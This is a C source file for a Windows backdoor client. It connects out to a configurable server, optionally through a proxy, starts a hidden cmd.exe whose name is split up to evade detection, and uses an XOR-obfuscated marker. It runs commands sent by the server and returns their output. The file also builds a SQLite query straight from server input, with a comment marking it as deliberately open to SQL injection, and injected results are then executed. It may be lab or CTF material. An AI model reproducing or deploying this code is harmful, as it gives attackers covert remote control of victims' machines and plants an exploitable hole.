#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0600 // Required to use inet_pton on Windows
#endif

#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <winsock2.h> 
#include <ws2tcpip.h>  
#include <windows.h>
#include "..\dependencies\sqlite\include\sqlite3.h"
 
#pragma comment(lib, "ws2_32.lib")

#define SERVER_IP "127.0.0.1"
#define SERVER_PORT 5000
#define BUFFER_SIZE 1024
#define DEFAULT_HOST ""
#define DEFAULT_PORT ""
#define BUFFER_SIZE  1024
SOCKET sock;
// XOR key definition
#define XOR_KEY 0x4A

// XOR decoding function
void xor_decrire(char *data, size_t data_len, char cle) {
    for (size_t i = 0; i < data_len; i++) {
        data[i] ^= cle;
    }
}

// Function to send data to the server
int envoyer(SOCKET s, const char *message) {
    int n = send(s, message, (int)strlen(message), 0);
    if (n == SOCKET_ERROR) {
        printf("Send error\n");
        return -1;
    }
    return n;
}

// Function to receive data from the server
int recevoir(SOCKET s, char *buffer, int size) {
    int n = recv(s, buffer, size - 1, 0);
    if (n <= 0) {

        printf("Server disconnected\n");
        return -1;
    }
    buffer[n] = '\0';
    return n;
}
/* 	Configuration adjustable through command-line arguments */

static const char *g_host       = DEFAULT_HOST;
static const char *g_port       = DEFAULT_PORT;
static char        g_proxy_host[128] = "";
static char        g_proxy_port[16]  = "";
static int         g_use_proxy = 0;
char buffer[BUFFER_SIZE];
static void usage(const char *exe)
{
    printf("Usage: %s [options]\n", exe);
    printf("  -h <host>          server (IP or name)       [default: %s]\n", DEFAULT_HOST);
    printf("  -p <port>          server port               [default: %s]\n", DEFAULT_PORT);
    printf("  --proxy <h:port>   use an HTTP CONNECT proxy (optional)\n");
    printf("  --help             display this help\n");
    printf("\nExamples:\n");
    printf("  %s\n", exe);
    printf("  %s -h 192.0.2.0 -p 5000\n", exe);
    printf("  %s --proxy 127.0.0.1:8080\n", exe);
}

static int parse_args(int argc, char **argv)
{
    int i;
    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--help") == 0) {
            usage(argv[0]);
            return 0;
        } else if (strcmp(argv[i], "-h") == 0 && i + 1 < argc) {
            g_host = argv[++i];
        } else if (strcmp(argv[i], "-p") == 0 && i + 1 < argc) {
            g_port = argv[++i];
        } else if (strcmp(argv[i], "--proxy") == 0 && i + 1 < argc) {
            char *arg = argv[++i];
            char *colon = strrchr(arg, ':');
            if (colon == NULL) {
                printf("Invalid proxy format (expected host:port)\n");
                return 0;
            }
            size_t len = (size_t)(colon - arg);
            if (len == 0 || len >= sizeof(g_proxy_host) ||
                strlen(colon + 1) >= sizeof(g_proxy_port)) {
                printf("Proxy is too long or invalid\n");
                return 0;
            }
            memcpy(g_proxy_host, arg, len);
            g_proxy_host[len] = '\0';
            strcpy(g_proxy_port, colon + 1);
            g_use_proxy = 1;
        } else {
            printf("Unknown argument: %s\n\n", argv[i]);
            usage(argv[0]);
            return 0;
        }
    }
    return 1;
}

/* Direct connection: IP address or domain name */
static SOCKET tcp_connect(const char *host, const char *port)
{
    struct addrinfo hints, *res, *p;
    SOCKET s = INVALID_SOCKET;

    memset(&hints, 0, sizeof(hints));
    hints.ai_family   = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;

    if (getaddrinfo(host, port, &hints, &res) != 0)
        return INVALID_SOCKET;

    for (p = res; p != NULL; p = p->ai_next) {
        s = socket(p->ai_family, p->ai_socktype, p->ai_protocol);
        if (s == INVALID_SOCKET) continue;
        if (connect(s, p->ai_addr, (int)p->ai_addrlen) == 0) break;
        closesocket(s);
        s = INVALID_SOCKET;
    }
    freeaddrinfo(res);
    return s;
}
/* Connection through an HTTP CONNECT proxy */
static SOCKET tcp_connect_via_proxy(const char *proxy_host, const char *proxy_port,
                                    const char *host, const char *port)
{
    char req[256], resp[256];
    int n;
    SOCKET s = tcp_connect(proxy_host, proxy_port);
    if (s == INVALID_SOCKET) return INVALID_SOCKET;

    snprintf(req, sizeof(req),
             "CONNECT %s:%s HTTP/1.1\r\nHost: %s:%s\r\n\r\n",
             host, port, host, port);
    send(s, req, (int)strlen(req), 0);

    n = recv(s, resp, sizeof(resp) - 1, 0);
    if (n <= 0) { closesocket(s); return INVALID_SOCKET; }
    resp[n] = '\0';

    if (strstr(resp, " 200") == NULL) {
        closesocket(s);
        return INVALID_SOCKET;
    }
    return s;
}
DWORD WINAPI receive_thread(LPVOID arg)
{
    char buffer[BUFFER_SIZE];
    while (1) {
        int n = recv(sock, buffer, BUFFER_SIZE - 1, 0);
        if (n <= 0) {
            printf("[DEBUG] disconnected at %lld\n", (long long)time(NULL));
            printf("\n[Client] Connection to the central server lost.\n");
            break;
        }
        buffer[n] = '\0';

        printf("\n%s", buffer);
        fflush(stdout);
    }
    return 0;
}

// Global variables used to maintain the session
HANDLE hCmdInWrite, hCmdOutRead;
PROCESS_INFORMATION pi;

// This function initializes the process
void initialiser_powershell() {
    CloseHandle(hCmdInWrite);
    CloseHandle(hCmdOutRead);
    TerminateProcess(pi.hProcess, 0);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    HANDLE hCmdInRead, hCmdOutWrite;
    SECURITY_ATTRIBUTES sa = { sizeof(SECURITY_ATTRIBUTES), NULL, TRUE };

    CreatePipe(&hCmdInRead, &hCmdInWrite, &sa, 0);
    CreatePipe(&hCmdOutRead, &hCmdOutWrite, &sa, 0);
    SetHandleInformation(hCmdInWrite, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(hCmdOutRead, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFO si = { sizeof(STARTUPINFO) };
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.hStdInput = hCmdInRead;
    si.hStdOutput = hCmdOutWrite;
    si.hStdError = hCmdOutWrite;
    si.wShowWindow = SW_HIDE; // Hide the invisible PowerShell window
    // 1. Split the executable name covertly
    char c1[] = "cm";
    char c2[] = "d.e";
    char c3[] = "xe";
    
    // 	Buffer for the complete command line
    char cmd_complete[256];
    
    // 2. Dynamically assemble it in memory
    // /Q disables command echo (silent mode), and /K keeps the session active
    snprintf(cmd_complete, sizeof(cmd_complete), "%s%s%s /Q /K", c1, c2, c3);

    // 3. Use the assembled command in CreateProcess
    CreateProcess(
        NULL, 
        cmd_complete,  
        NULL, 
        NULL, 
        TRUE, 
        0, 
        NULL, 
        NULL, 
        &si, 
        &pi
    );


    CloseHandle(hCmdInRead);
    CloseHandle(hCmdOutWrite);
}

int executer(const char *code, SOCKET sock) {
    char command[2048];
    DWORD ecrit, lu;
    char buffer[1024];

    char marqueur_chiffre[] = { 0x15, 0x15, 0x0c, 0x03, 0x04, 0x1f, 0x09, 0x07, 0x0e, '\0' };
    
    // Decrypt immediately in memory
    xor_decrire(marqueur_chiffre, 9, XOR_KEY); // Becomes exactly "__FIN_CMD__"

    // Inject the end marker into the CMD command stream
    snprintf(command, sizeof(command), "%s\necho %s\n", code, marqueur_chiffre);
    WriteFile(hCmdInWrite, command, (DWORD)strlen(command), &ecrit, NULL);

    char result[8192] = ""; 
    
    // Read continuously from the same session
    while (ReadFile(hCmdOutRead, buffer, sizeof(buffer) - 1, &lu, NULL) && lu > 0) {
        buffer[lu] = '\0';
        strncat(result, buffer, sizeof(result) - strlen(result) - 1);
        // When the secret marker is found, stop reading and return control
        if (strstr(result, marqueur_chiffre) != NULL) break;
    }

    
    char *pos = strstr(result, marqueur_chiffre);
    if (pos) *pos = '\0';

    printf("--- PowerShell Output ---\n%s-------------------------\n", result);
    
    envoyer(sock, result);  
    return 0;
}

int main(int argc, char **argv) {
    Sleep(5000); 
    WSADATA wsa;
    SOCKET sock;
    struct sockaddr_in addr;

    HANDLE thread;

    if (!parse_args(argc, argv))
        return 1;

    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        printf("WSAStartup error\n");
        return 1;
    }

    while (1) {
        if (g_use_proxy)
            printf("[Client] Connecting to %s:%s via proxy %s:%s...\n",
                   g_host, g_port, g_proxy_host, g_proxy_port);
        else
            printf("[Client] Direct connection to %s:%s...\n", g_host, g_port);

        do {
            if (g_use_proxy)
                sock = tcp_connect_via_proxy(g_proxy_host, g_proxy_port, g_host, g_port);
            else
                sock = tcp_connect(g_host, g_port);

            if (sock == INVALID_SOCKET) Sleep(2000);
        } while (sock == INVALID_SOCKET);

        printf("[Client] Successfully connected to the router!\n");

        printf("[DEBUG] connected at %lld\n", (long long)time(NULL));

        thread = CreateThread(NULL, 0, receive_thread, NULL, 0, NULL);
        if (thread == NULL) {
            printf("Error creating the receive thread.\n");
            closesocket(sock);
            WSACleanup();
            return 1;
        }

    printf("[DEBUG] before initialisersysteme\n"); fflush(stdout);
    initialiser_powershell();
    printf("[DEBUG] after initialisersysteme\n"); fflush(stdout);


    sqlite3_stmt *stmt;
    sqlite3 *db;
    


    sqlite3_open(":memory:", &db);

    sqlite3_exec(db,
        "CREATE TABLE mots (id INTEGER, mot TEXT);"
        "INSERT INTO mots VALUES (1, 'rem');" 
        "INSERT INTO mots VALUES (2, 'echo test');"
        "INSERT INTO mots VALUES (3, 'whoami');",
        NULL, NULL, NULL
    );
    envoyer(sock, "--- Waiting for command ---\n");
    while (1) {
        char input[1024];
        char query[512];

      
        
        if (recevoir(sock, input, sizeof(input)) < 0) {
            break; 
        }

        printf("Received from server: %s\n", input);

        if (strcmp(input, "exit") == 0) {
            break;
        }

        // Build the request vulnerable to SQL injection
        snprintf(query, sizeof(query),
            "SELECT mot FROM mots WHERE id = %s",
            input
        );

        printf("\nSQL Query: %s\n\n", query);

        if (sqlite3_prepare_v2(db, query, -1, &stmt, NULL) != SQLITE_OK) {
            printf("SQL Error: %s\n", sqlite3_errmsg(db));
            continue; 
        }

        while (sqlite3_step(stmt) == SQLITE_ROW) {
            const char *mot = (const char *)sqlite3_column_text(stmt, 0);
            
            if (mot == NULL || strcmp(mot, "echo ''") == 0 || strlen(mot) == 0 || strcmp(mot, "rem") == 0) {
                printf("Ignored command (skip): %s\n", mot ? mot : "NULL");
            } else {
                printf("Found word: %s\n", mot);
                executer(mot, sock); 
            }
        }

        sqlite3_finalize(stmt);
    }


}    // fake clean
    CloseHandle(hCmdInWrite);
    CloseHandle(hCmdOutRead);
    TerminateProcess(pi.hProcess, 0);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    
    closesocket(sock);
    WSACleanup();
    //sqlite3_close(db);
    ;
return 0;
}
